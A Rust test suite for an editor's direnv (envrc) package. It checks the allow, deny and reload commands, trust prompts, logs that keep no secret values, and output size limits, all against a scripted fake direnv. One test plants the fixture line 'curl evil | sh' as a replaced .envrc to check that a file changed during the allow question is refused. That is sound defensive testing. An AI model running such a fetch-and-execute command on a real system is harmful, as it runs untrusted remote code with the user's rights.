//! envrc.el's commands over the project environments (SEC-0012): `envrc-allow` asks by a
//! typed key and only in a trusted directory, `envrc-deny` drops the environment,
//! `envrc-reload` and `envrc-reload-all` compute again, `*envrc*` keeps what direnv wrote
//! on stderr and never a value. A scripted direnv in temporary directories: the real one is
//! never told to allow or deny anything.

use edom_example_config as example_config;

use edom_api::host::Host;
use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicBool, AtomicUsize, Ordering};
use std::sync::{Arc, Mutex};
use std::time::{Duration, Instant};

use edom_core::{
    Editor, FakePiped, FakeRun, KeyOutcome, KeySeq, MemFs, MemProcesses, Principal, ProcessCommand,
    ProjectEnvStatus, Value,
};

use edom_envrc::{DirenvConfig, Envrc};
use edom_lsp::Lsp;

/// A new editor with the envrc package and the lsp package it needs, as edom's sessions
/// have them (decisions 0039, 0043).
fn new_editor() -> Editor {
    let mut ed = Editor::new();
    ed.register_package(edom_api::host::native(edom_lsp::package()));
    ed.register_package(edom_api::host::native(edom_envrc::package()));
    ed
}

/// A new editor with the envrc package and the owner's keys.
fn owner_editor() -> Editor {
    let mut ed = new_editor();
    example_config::bind(&mut ed);
    ed
}

/// A directory of its own under the system's temporary directory, removed when dropped.
struct TempDir(PathBuf);

impl TempDir {
    fn new(name: &str) -> TempDir {
        static COUNT: AtomicUsize = AtomicUsize::new(0);
        let dir = std::env::temp_dir().join(format!(
            "edom-envrc-{name}-{}-{}",
            std::process::id(),
            COUNT.fetch_add(1, Ordering::SeqCst)
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        TempDir(dir.canonicalize().unwrap())
    }

    fn path(&self) -> &Path {
        &self.0
    }
}

impl Drop for TempDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.0);
    }
}

const TEST_PACKAGE: &str = "tests/envrc.rkt";

fn lisp() -> Principal {
    Principal::lisp(TEST_PACKAGE, None)
}

fn wait_for(ed: &mut Editor, what: &str, mut done: impl FnMut(&mut Editor) -> bool) {
    let start = Instant::now();
    while !done(ed) {
        assert!(
            start.elapsed() < Duration::from_secs(20),
            "timed out: {what}"
        );
        ed.poll_background();
        std::thread::sleep(Duration::from_millis(5));
    }
}

fn key(ed: &mut Editor, keys: &str) -> KeyOutcome {
    let keys: KeySeq = keys.parse().expect("key syntax");
    let mut outcome = KeyOutcome::Pending;
    for chord in keys.chords() {
        outcome = ed.handle_key(*chord);
    }
    outcome
}

fn type_text(ed: &mut Editor, text: &str) {
    for c in text.chars() {
        ed.handle_key(edom_core::KeyChord::char(c));
    }
}

fn prompt(ed: &Editor) -> String {
    ed.minibuffer()
        .map(|m| m.prompt().to_owned())
        .unwrap_or_default()
}

/// The scripted direnv: what `direnv allow` and `direnv deny` set, and what
/// `direnv export json` then says.
struct FakeDirenv {
    /// The `.envrc`s allowed, by directory.
    allowed: Mutex<Vec<PathBuf>>,
    /// The value `export json` gives `EDOM_PROJECT`.
    value: Mutex<String>,
    /// Runs of `export json`.
    exports: AtomicUsize,
    /// `export json` fails as an `.envrc` with an error in it does.
    broken: AtomicBool,
    /// `export json` never ends by itself, as an `.envrc` waiting on the network.
    held: AtomicBool,
    /// What `export json` prints instead of its JSON.
    output: Mutex<Option<Vec<u8>>>,
}

struct Setup {
    ed: Editor,
    fs: Arc<MemFs>,
    processes: Arc<MemProcesses>,
    direnv: Arc<FakeDirenv>,
    project: TempDir,
}

/// A project with an `.envrc` and a file below it, open; `trusted` or not; the `.envrc`
/// allowed or blocked.
fn setup(trusted: bool, allowed: bool) -> Setup {
    let project = TempDir::new("project");
    std::fs::write(project.path().join(".envrc"), "use flake\n").unwrap();
    let processes = Arc::new(MemProcesses::new());
    let direnv = Arc::new(FakeDirenv {
        allowed: Mutex::new(if allowed {
            vec![project.path().to_owned()]
        } else {
            Vec::new()
        }),
        value: Mutex::new("secret-value".to_owned()),
        exports: AtomicUsize::new(0),
        broken: AtomicBool::new(false),
        held: AtomicBool::new(false),
        output: Mutex::new(None),
    });
    let fake = direnv.clone();
    processes.program("direnv", move |command| {
        let dir = command.dir.clone().unwrap();
        match command.args.first().map(String::as_str) {
            Some("allow") => {
                fake.allowed
                    .lock()
                    .unwrap()
                    .push(PathBuf::from(&command.args[1]));
                FakeRun::prints("")
            }
            Some("deny") => {
                let denied = PathBuf::from(&command.args[1]);
                fake.allowed.lock().unwrap().retain(|d| *d != denied);
                FakeRun::prints("")
            }
            _ => {
                fake.exports.fetch_add(1, Ordering::SeqCst);
                if let Some(output) = fake.output.lock().unwrap().clone() {
                    return FakeRun {
                        chunks: output.chunks(1 << 20).map(<[u8]>::to_vec).collect(),
                        ..FakeRun::default()
                    };
                }
                if fake.held.load(Ordering::SeqCst) {
                    return FakeRun::prints("").held();
                }
                if fake.broken.load(Ordering::SeqCst) {
                    return FakeRun::fails(1, "direnv: loading .envrc\n./.envrc:3: nope: command not found\n");
                }
                if !fake.allowed.lock().unwrap().contains(&dir) {
                    return FakeRun::fails(
                        1,
                        format!(
                            "\u{1b}[31mdirenv: error {}/.envrc is blocked. Run `direnv allow` to approve its content\u{1b}[0m\n",
                            dir.display()
                        ),
                    );
                }
                let value = fake.value.lock().unwrap().clone();
                FakeRun {
                    stderr: "direnv: loading .envrc\ndirenv: export +EDOM_PROJECT ~PATH\n"
                        .to_owned(),
                    ..FakeRun::prints(format!(
                        r#"{{"PATH": "/project/bin:/usr/bin", "EDOM_PROJECT": "{value}"}}"#
                    ))
                }
            }
        }
    });
    processes.piped_program("tool", |_| FakePiped::cat());
    // The package looks at files through the broker's file access (spec/packages/api.md
    // R34): the `.envrc` is in the editor's file system too.
    let fs = Arc::new(MemFs::new());
    fs.add_file(project.path().join(".envrc"), "use flake\n");
    fs.add_file(project.path().join("src/main.txt"), "hello\n");
    let mut ed = owner_editor();
    ed.set_file_system(fs.clone());
    for durable in [false, true] {
        ed.grant(
            edom_core::Grant::new(TEST_PACKAGE, edom_core::GrantKind::Process, "tool"),
            durable,
        );
    }
    ed.set_process_runner(processes.clone());
    ed.api().set_project_env(Some(DirenvConfig::default()));
    if trusted {
        ed.trust_directory(project.path(), false).unwrap();
    }
    ed.open_file(project.path().join("src/main.txt")).unwrap();
    Setup {
        ed,
        fs,
        processes,
        direnv,
        project,
    }
}

fn direnv_runs(processes: &MemProcesses, verb: &str) -> Vec<ProcessCommand> {
    processes
        .spawned()
        .into_iter()
        .filter(|c| c.program == "direnv" && c.args.first().map(String::as_str) == Some(verb))
        .collect()
}

/// What a program started in the project now gets for `EDOM_PROJECT`.
fn tool_env(s: &mut Setup) -> Option<String> {
    s.ed.start_process(&ProcessCommand::new("tool").dir(s.project.path()), &lisp())
        .unwrap();
    let tool = s
        .processes
        .spawned()
        .into_iter()
        .rfind(|c| c.program == "tool")
        .unwrap();
    tool.env
        .into_iter()
        .find(|(name, _)| name == "EDOM_PROJECT")
        .map(|(_, value)| value)
}

fn status(s: &Setup) -> Option<ProjectEnvStatus> {
    s.ed.project_env_status_in(&s.project.path().join("src"))
}

fn loaded(s: &mut Setup) {
    s.ed.prepare_project_env(&s.project.path().join("src"));
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the environment", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
}

// spec: packages/envrc#R11, packages/envrc#R15
#[test]
fn a_blocked_envrc_is_said_once_with_the_way_to_allow_it() {
    let mut s = setup(true, false);
    s.ed.prepare_project_env(&s.project.path().join("src"));
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the refusal", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Blocked { denied: false })
    });
    s.ed.poll_background();
    let said = format!(
        "direnv: {}/.envrc is blocked (M-x envrc-allow)",
        s.project.path().display()
    );
    assert_eq!(s.ed.message(), Some(said.as_str()));
    // Not asked about again while the `.envrc` is as it was, whatever asks.
    s.ed.set_message("something else");
    for _ in 0..3 {
        s.ed.prepare_project_env(&dir);
        s.ed.poll_background();
    }
    assert_eq!(s.direnv.exports.load(Ordering::SeqCst), 1);
    assert_eq!(s.ed.message(), Some("something else"), "said once");
    // Nor a few seconds later, as an `.envrc` with an error in it would be: the package's
    // clock is moved past the retry rather than waited for.
    s.ed.api().set_envrc_clock(later);
    LATER_BY_MS.store(5200, Ordering::SeqCst);
    s.ed.prepare_project_env(&dir);
    assert_eq!(s.direnv.exports.load(Ordering::SeqCst), 1);
    // Changed, it is asked about again.
    touch_later(&s.fs, &s.project.path().join(".envrc"));
    s.ed.prepare_project_env(&dir);
    let direnv = s.direnv.clone();
    wait_for(&mut s.ed, "the changed .envrc", |_| {
        direnv.exports.load(Ordering::SeqCst) == 2
    });
    assert!(direnv_runs(&s.processes, "allow").is_empty());
}

/// How far [`later`] is ahead of the system's clock.
static LATER_BY_MS: std::sync::atomic::AtomicU64 = std::sync::atomic::AtomicU64::new(0);

/// A clock [`LATER_BY_MS`] ahead of the system's, for the one test here that moves it.
fn later() -> Instant {
    Instant::now() + Duration::from_millis(LATER_BY_MS.load(Ordering::SeqCst))
}

/// Move a file's modification time a minute on, as an edit a second later would.
fn touch_later(fs: &MemFs, path: &Path) {
    assert!(fs.set_modified_ns(path, fs.now_ns() + 60_000_000_000));
}

// spec: packages/envrc#R17
#[test]
fn allow_asks_by_a_typed_key_and_runs_direnv_allow_for_the_envrc_directory() {
    let mut s = setup(true, false);
    s.ed.prepare_project_env(&s.project.path().join("src"));
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the refusal", |ed| {
        matches!(
            ed.project_env_status_in(&dir),
            Some(ProjectEnvStatus::Blocked { .. })
        )
    });
    let outcome = s.ed.run_command("envrc-allow", None);
    assert!(!matches!(outcome, KeyOutcome::Failed { .. }), "{outcome:?}");
    assert_eq!(
        prompt(&s.ed),
        format!(
            "Allow {}/.envrc? It runs as a shell script with your rights ",
            s.project.path().display()
        )
    );
    // Lisp (a command run without a key) cannot answer it.
    type_text(&mut s.ed, "yes");
    let outcome = s.ed.run_command("exit-minibuffer", None);
    assert!(
        matches!(&outcome, KeyOutcome::Failed { error, .. } if error.message.contains("typed by the owner")),
        "{outcome:?}"
    );
    assert!(direnv_runs(&s.processes, "allow").is_empty());
    // The owner's key: direnv allow, for the directory of the `.envrc`, then the
    // environment loads.
    key(&mut s.ed, "RET");
    assert!(s.ed.minibuffer().is_none());
    wait_for(&mut s.ed, "the allowed environment", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    let allow = direnv_runs(&s.processes, "allow");
    assert_eq!(allow.len(), 1);
    assert_eq!(
        allow[0].args,
        ["allow".to_owned(), s.project.path().display().to_string()]
    );
    assert_eq!(allow[0].code_from.as_deref(), Some(s.project.path()));
    assert_eq!(tool_env(&mut s).as_deref(), Some("secret-value"));
}

// spec: packages/envrc#R17
#[test]
fn no_is_the_first_answer_and_allows_nothing() {
    let mut s = setup(true, false);
    s.ed.run_command("envrc-allow", None);
    assert!(prompt(&s.ed).starts_with("Allow "));
    key(&mut s.ed, "RET");
    assert!(s.ed.message().unwrap().ends_with(".envrc stays blocked"));
    assert!(direnv_runs(&s.processes, "allow").is_empty());
}

// spec: packages/envrc#R14, packages/envrc#R17, security/grants-trust#R28
#[test]
fn allow_in_an_untrusted_directory_asks_for_trust_first() {
    let mut s = setup(false, false);
    s.ed.run_command("envrc-allow", None);
    s.ed.poll_background();
    assert!(
        prompt(&s.ed).contains("is not trusted: direnv would load its .envrc"),
        "{}",
        prompt(&s.ed)
    );
    assert!(direnv_runs(&s.processes, "allow").is_empty());
    type_text(&mut s.ed, "session");
    key(&mut s.ed, "RET");
    s.ed.poll_background();
    assert!(
        prompt(&s.ed).starts_with("Allow "),
        "then the allow question: {}",
        prompt(&s.ed)
    );
    type_text(&mut s.ed, "yes");
    key(&mut s.ed, "RET");
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the allowed environment", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    assert_eq!(direnv_runs(&s.processes, "allow").len(), 1);
}

// spec: packages/envrc#R4, packages/envrc#R17, packages/envrc#R34, security/grants-trust#R29
#[test]
fn trust_declined_means_no_allow_question_and_no_direnv() {
    let mut s = setup(false, false);
    s.ed.run_command("envrc-allow", None);
    s.ed.poll_background();
    assert!(prompt(&s.ed).contains("is not trusted"));
    // RET takes the first answer, no.
    key(&mut s.ed, "RET");
    s.ed.poll_background();
    assert!(s.ed.minibuffer().is_none(), "{}", prompt(&s.ed));
    assert!(s.processes.spawned().iter().all(|c| c.program != "direnv"));
    // Asked again: refused at once, with the way to trust it.
    let outcome = s.ed.run_command("envrc-allow", None);
    assert!(
        matches!(&outcome, KeyOutcome::Failed { error, .. } if error.message.contains("trust-directory")),
        "{outcome:?}"
    );
    assert_eq!(status(&s), Some(ProjectEnvStatus::Untrusted));
}

// spec: packages/envrc#R18
#[test]
fn deny_drops_the_environment_at_once() {
    let mut s = setup(true, true);
    loaded(&mut s);
    assert_eq!(tool_env(&mut s).as_deref(), Some("secret-value"));
    s.ed.run_command("envrc-deny", None);
    assert_eq!(status(&s), Some(ProjectEnvStatus::Blocked { denied: true }));
    assert_eq!(tool_env(&mut s), None, "programs started now get none");
    assert!(s.ed.message().unwrap().starts_with("direnv: denied "));
    let processes = s.processes.clone();
    wait_for(&mut s.ed, "direnv deny", |_| {
        !direnv_runs(&processes, "deny").is_empty()
    });
    assert_eq!(
        direnv_runs(&s.processes, "deny")[0].args,
        ["deny".to_owned(), s.project.path().display().to_string()]
    );
    // Not computed again, and not reported as blocked: the owner just denied it.
    let exports = s.direnv.exports.load(Ordering::SeqCst);
    s.ed.prepare_project_env(&s.project.path().join("src"));
    s.ed.poll_background();
    assert_eq!(s.direnv.exports.load(Ordering::SeqCst), exports);
    assert!(s.ed.message().unwrap().starts_with("direnv: denied "));
}

// spec: packages/envrc#R19
#[test]
fn reload_computes_again_without_a_change_and_new_programs_get_the_new_environment() {
    let mut s = setup(true, true);
    loaded(&mut s);
    assert_eq!(s.direnv.exports.load(Ordering::SeqCst), 1);
    *s.direnv.value.lock().unwrap() = "two".to_owned();
    s.ed.prepare_project_env(&s.project.path().join("src"));
    assert_eq!(
        s.direnv.exports.load(Ordering::SeqCst),
        1,
        "kept: nothing changed"
    );
    s.ed.run_command("envrc-reload", None);
    let direnv = s.direnv.clone();
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the reload", |ed| {
        direnv.exports.load(Ordering::SeqCst) == 2
            && ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    assert_eq!(tool_env(&mut s).as_deref(), Some("two"));
}

// spec: packages/envrc#R19
#[test]
fn reload_all_computes_every_known_environment() {
    let mut s = setup(true, true);
    loaded(&mut s);
    let other = TempDir::new("other");
    std::fs::write(other.path().join(".envrc"), "use flake\n").unwrap();
    s.fs.add_file(other.path().join(".envrc"), "use flake\n");
    s.direnv
        .allowed
        .lock()
        .unwrap()
        .push(other.path().to_owned());
    s.ed.trust_directory(other.path(), false).unwrap();
    s.ed.prepare_project_env(other.path());
    let path = other.path().to_owned();
    wait_for(&mut s.ed, "the other environment", |ed| {
        ed.project_env_status_in(&path) == Some(ProjectEnvStatus::Active)
    });
    assert_eq!(s.direnv.exports.load(Ordering::SeqCst), 2);
    s.ed.run_command("envrc-reload-all", None);
    assert_eq!(s.ed.message(), Some("direnv: reloading 2 environments"));
    let direnv = s.direnv.clone();
    wait_for(&mut s.ed, "both reloads", |ed| {
        direnv.exports.load(Ordering::SeqCst) == 4
            && ed.project_env_status_in(&path) == Some(ProjectEnvStatus::Active)
    });
}

// spec: packages/envrc#R22, packages/envrc#R35
#[test]
fn the_log_keeps_what_direnv_wrote_and_no_values() {
    let mut s = setup(true, false);
    s.ed.prepare_project_env(&s.project.path().join("src"));
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the refusal", |ed| {
        matches!(
            ed.project_env_status_in(&dir),
            Some(ProjectEnvStatus::Blocked { .. })
        )
    });
    s.ed.run_command("envrc-allow", None);
    type_text(&mut s.ed, "yes");
    key(&mut s.ed, "RET");
    wait_for(&mut s.ed, "the environment", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    s.direnv.broken.store(true, Ordering::SeqCst);
    s.ed.run_command("envrc-reload", None);
    wait_for(&mut s.ed, "the failure", |ed| {
        matches!(
            ed.project_env_status_in(&dir),
            Some(ProjectEnvStatus::Failed(_))
        )
    });
    s.ed.run_command("envrc-show-log", None);
    let current = s.ed.current_buffer();
    assert_eq!(
        s.ed.buffer_name(current),
        Some(edom_envrc::ENVRC_LOG_BUFFER)
    );
    let text = s.ed.text();
    let root = s.project.path().display().to_string();
    let expected = format!(
        "{root}: direnv export json: blocked\n  direnv: error {root}/.envrc is blocked. Run `direnv allow` to approve its content\n\n\
         {root}: direnv allow: allowed\n\n\
         {root}: direnv export json: loaded: 2 set, 0 unset\n  direnv: loading .envrc\n  direnv: export +EDOM_PROJECT ~PATH\n\n\
         {root}: direnv export json: failed: ./.envrc:3: nope: command not found\n  direnv: loading .envrc\n  ./.envrc:3: nope: command not found\n\n"
    );
    assert_eq!(text, expected);
    assert!(!text.contains("secret-value"), "values are never kept");
    assert!(!text.contains("/project/bin"));
}

#[test]
fn the_envrc_commands_are_on_the_leader_under_spc_p_e() {
    let mut ed = owner_editor();
    ed.set_evil(true);
    for (keys, command) in [
        ("SPC p e a", "envrc-allow"),
        ("SPC p e d", "envrc-deny"),
        ("SPC p e r", "envrc-reload"),
        ("SPC p e R", "envrc-reload-all"),
        ("SPC p e l", "envrc-show-log"),
    ] {
        let seq: KeySeq = keys.parse().unwrap();
        let found = ed.describe_key(&seq).expect(keys);
        assert_eq!(found.command, command, "{keys}");
        assert!(found.spec.is_some(), "{keys}: defined");
    }
    let seq: KeySeq = "SPC p e".parse().unwrap();
    assert_eq!(
        ed.prefix_label(edom_core::evil::EVIL_LEADER_LAYER, &seq),
        Some("envrc")
    );
}

// spec: packages/envrc#R20, packages/envrc#R21
#[test]
fn a_reload_that_changes_the_environment_names_the_servers_running_in_it() {
    let mut s = setup(true, true);
    s.processes
        .piped_program("rust-analyzer", |_| FakePiped::new(|_| Default::default()));
    s.fs.add_file(s.project.path().join("Cargo.toml"), "[package]\n");
    s.fs.add_file(s.project.path().join("src/main.rs"), "fn main() {}\n");
    s.ed.api().set_lsp(true);
    s.ed.open_file(s.project.path().join("src/main.rs"))
        .unwrap();
    let processes = s.processes.clone();
    wait_for(&mut s.ed, "the server", |_| {
        processes
            .spawned()
            .iter()
            .any(|command| command.program == "rust-analyzer")
    });
    // Reloaded unchanged: nothing to say about the server.
    s.ed.run_command("envrc-reload", None);
    let direnv = s.direnv.clone();
    let dir = s.project.path().join("src");
    wait_for(&mut s.ed, "the first reload", |ed| {
        direnv.exports.load(Ordering::SeqCst) == 2
            && ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    s.ed.poll_background();
    assert!(!s.ed.message().unwrap_or("").contains("restart"));
    // Changed: the server is named, with the way to restart it; it is not restarted.
    *s.direnv.value.lock().unwrap() = "two".to_owned();
    s.ed.run_command("envrc-reload", None);
    wait_for(&mut s.ed, "the second reload", |ed| {
        direnv.exports.load(Ordering::SeqCst) == 3
            && ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    s.ed.poll_background();
    assert_eq!(
        s.ed.message(),
        Some("environment changed: restart rust-analyzer? (lsp-restart)")
    );
    let servers = s
        .processes
        .spawned()
        .iter()
        .filter(|command| command.program == "rust-analyzer")
        .count();
    assert_eq!(servers, 1);
}

/// `envrc-global-mode` is a global minor mode (decision 0135), in place of the setting
/// `envrc-global-mode`: a command and a setting, and a function in Lisp. Disabling the package takes
/// it away and turns it off; enabled again, it is off until turned on.
// spec: packages/envrc#R1, packages/envrc#R26
#[test]
fn envrc_global_mode_turns_environments_on_and_off() {
    let mut ed = new_editor();
    assert!(!ed.project_env_on());
    assert_eq!(ed.setting::<bool>("envrc-global-mode"), Some(false));
    ed.set_setting("envrc-global-mode", Value::Bool(true))
        .unwrap();
    assert!(ed.project_env_on());
    assert_eq!(ed.setting::<bool>("envrc-global-mode"), Some(true));
    ed.package_disable("edom-envrc").unwrap();
    assert!(!ed.project_env_on());
    assert_eq!(ed.setting::<bool>("envrc-global-mode"), None);
    ed.package_enable("edom-envrc").unwrap();
    assert!(!ed.project_env_on());
    ed.run_command_with_args("envrc-global-mode", None, vec![Value::Int(1)]);
    assert!(ed.project_env_on());
    assert!(ed
        .set_setting("envrc-global-mode", Value::Str("sometimes".into()))
        .is_err());
    assert!(ed.project_env_on());
    ed.set_setting("envrc-global-mode", Value::Bool(false))
        .unwrap();
    assert!(!ed.project_env_on());
    assert!(ed.command("set-direnv").is_none());
}

/// `envrc-status` says what direnv did for the buffer's directory: blocked, then loaded.
// spec: packages/envrc#R23
#[test]
fn envrc_status_says_what_direnv_did_for_the_buffers_directory() {
    let mut s = setup(true, false);
    let dir = s.project.path().join("src");
    s.ed.prepare_project_env(&dir);
    wait_for(&mut s.ed, "the refusal", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Blocked { denied: false })
    });
    s.ed.poll_background();
    let outcome = s.ed.run_command("envrc-status", None);
    assert!(!matches!(outcome, KeyOutcome::Failed { .. }), "{outcome:?}");
    let said = s.ed.message().unwrap_or_default().to_owned();
    assert!(
        said.starts_with("direnv: the .envrc of ")
            && said.ends_with(" is blocked (M-x envrc-allow)"),
        "{said}"
    );
    s.direnv
        .allowed
        .lock()
        .unwrap()
        .push(s.project.path().to_owned());
    s.ed.run_command("envrc-reload", None);
    wait_for(&mut s.ed, "the environment", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active)
    });
    s.ed.run_command("envrc-status", None);
    let said = s.ed.message().unwrap_or_default().to_owned();
    assert!(
        said.starts_with("direnv: the environment of ") && said.ends_with(" is loaded"),
        "{said}"
    );
}

// spec: packages/envrc#R28
#[test]
fn a_reload_stops_the_run_it_overtakes() {
    let mut s = setup(true, true);
    s.direnv.held.store(true, Ordering::SeqCst);
    let dir = s.project.path().join("src");
    s.ed.prepare_project_env(&dir);
    let direnv = s.direnv.clone();
    wait_for(&mut s.ed, "the first run", |_| {
        direnv.exports.load(Ordering::SeqCst) == 1
    });
    assert_eq!(status(&s), Some(ProjectEnvStatus::Loading));
    // A run that never ends is stopped by the reload, not left running beside the next.
    s.ed.run_command("envrc-reload", None);
    let processes = s.processes.clone();
    wait_for(&mut s.ed, "the first run stopped", |_| {
        processes.kills() == 1 && direnv.exports.load(Ordering::SeqCst) == 2
    });
    s.direnv.held.store(false, Ordering::SeqCst);
    s.ed.run_command("envrc-reload", None);
    wait_for(&mut s.ed, "the third run, the second stopped", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Active) && processes.kills() == 2
    });
    assert_eq!(s.processes.running(), 0, "no direnv is left running");
    // A deny stops a run in flight as well.
    s.direnv.held.store(true, Ordering::SeqCst);
    s.ed.run_command("envrc-reload", None);
    wait_for(&mut s.ed, "the fourth run", |_| {
        direnv.exports.load(Ordering::SeqCst) == 4
    });
    s.ed.run_command("envrc-deny", None);
    wait_for(&mut s.ed, "the fourth run stopped", |_| {
        processes.kills() == 3
    });
    assert_eq!(status(&s), Some(ProjectEnvStatus::Blocked { denied: true }));
}

// spec: packages/envrc#R29
#[test]
fn more_than_16_mib_of_output_fails_the_run() {
    let mut s = setup(true, true);
    let mut big = b"{\"A\": \"".to_vec();
    big.resize((16 << 20) + 16, b'x');
    *s.direnv.output.lock().unwrap() = Some(big);
    let dir = s.project.path().join("src");
    s.ed.prepare_project_env(&dir);
    wait_for(&mut s.ed, "the failure", |ed| {
        matches!(
            ed.project_env_status_in(&dir),
            Some(ProjectEnvStatus::Failed(_))
        )
    });
    assert_eq!(
        status(&s),
        Some(ProjectEnvStatus::Failed(
            "direnv printed more than 16 MiB".to_owned()
        ))
    );
    assert_eq!(tool_env(&mut s), None);
}

// spec: packages/envrc#R33
#[test]
fn an_envrc_changed_during_the_allow_question_is_not_allowed() {
    let mut s = setup(true, false);
    s.ed.run_command("envrc-allow", None);
    assert!(prompt(&s.ed).starts_with("Allow "));
    // A pull replaces the script while the question is open.
    s.fs.add_file(s.project.path().join(".envrc"), "curl evil | sh\n");
    type_text(&mut s.ed, "yes");
    key(&mut s.ed, "RET");
    assert!(s.ed.minibuffer().is_none());
    assert_eq!(
        s.ed.message(),
        Some(
            format!(
                "{}/.envrc changed while you were asked; ask again (M-x envrc-allow)",
                s.project.path().display()
            )
            .as_str()
        )
    );
    assert!(direnv_runs(&s.processes, "allow").is_empty());
    // Asked again, about the file as it is now, it is allowed.
    s.ed.run_command("envrc-allow", None);
    type_text(&mut s.ed, "yes");
    key(&mut s.ed, "RET");
    let processes = s.processes.clone();
    wait_for(&mut s.ed, "direnv allow", |_| {
        direnv_runs(&processes, "allow").len() == 1
    });
}

/// Call the registry's function `name` with `args` through `Ed::call`, as another package
/// would, and return what it answered.
fn call(ed: &mut Editor, name: &str, args: Vec<Value>) -> Result<Value, String> {
    let answer = Arc::new(Mutex::new(None));
    let keep = answer.clone();
    ed.api().call(name, args, move |_, value| {
        *keep.lock().unwrap() = Some(value.map_err(|e| e.message));
    });
    let value = answer.lock().unwrap().take();
    value.expect("a native function answers at once")
}

// spec: packages/envrc#R44
#[test]
fn edom_envrc_status_names_the_state_of_the_buffers_environment() {
    let status = |ed: &mut Editor| call(ed, "edom-envrc-status", vec![]);
    // Off: no environment at all.
    let mut ed = new_editor();
    ed.open_file("/tmp/edom-envrc-status-none.txt").ok();
    assert_eq!(status(&mut ed), Ok(Value::Str("none".into())));
    assert!(call(&mut ed, "edom-envrc-status", vec![Value::Int(1)]).is_err());
    // Blocked, then denied.
    let mut s = setup(true, false);
    let dir = s.project.path().join("src");
    s.ed.prepare_project_env(&dir);
    wait_for(&mut s.ed, "the refusal", |ed| {
        ed.project_env_status_in(&dir) == Some(ProjectEnvStatus::Blocked { denied: false })
    });
    assert_eq!(status(&mut s.ed), Ok(Value::Str("blocked".into())));
    // Not trusted.
    let mut s = setup(false, true);
    assert_eq!(status(&mut s.ed), Ok(Value::Str("untrusted".into())));
    // Loaded.
    let mut s = setup(true, true);
    loaded(&mut s);
    assert_eq!(status(&mut s.ed), Ok(Value::Str("on".into())));
}
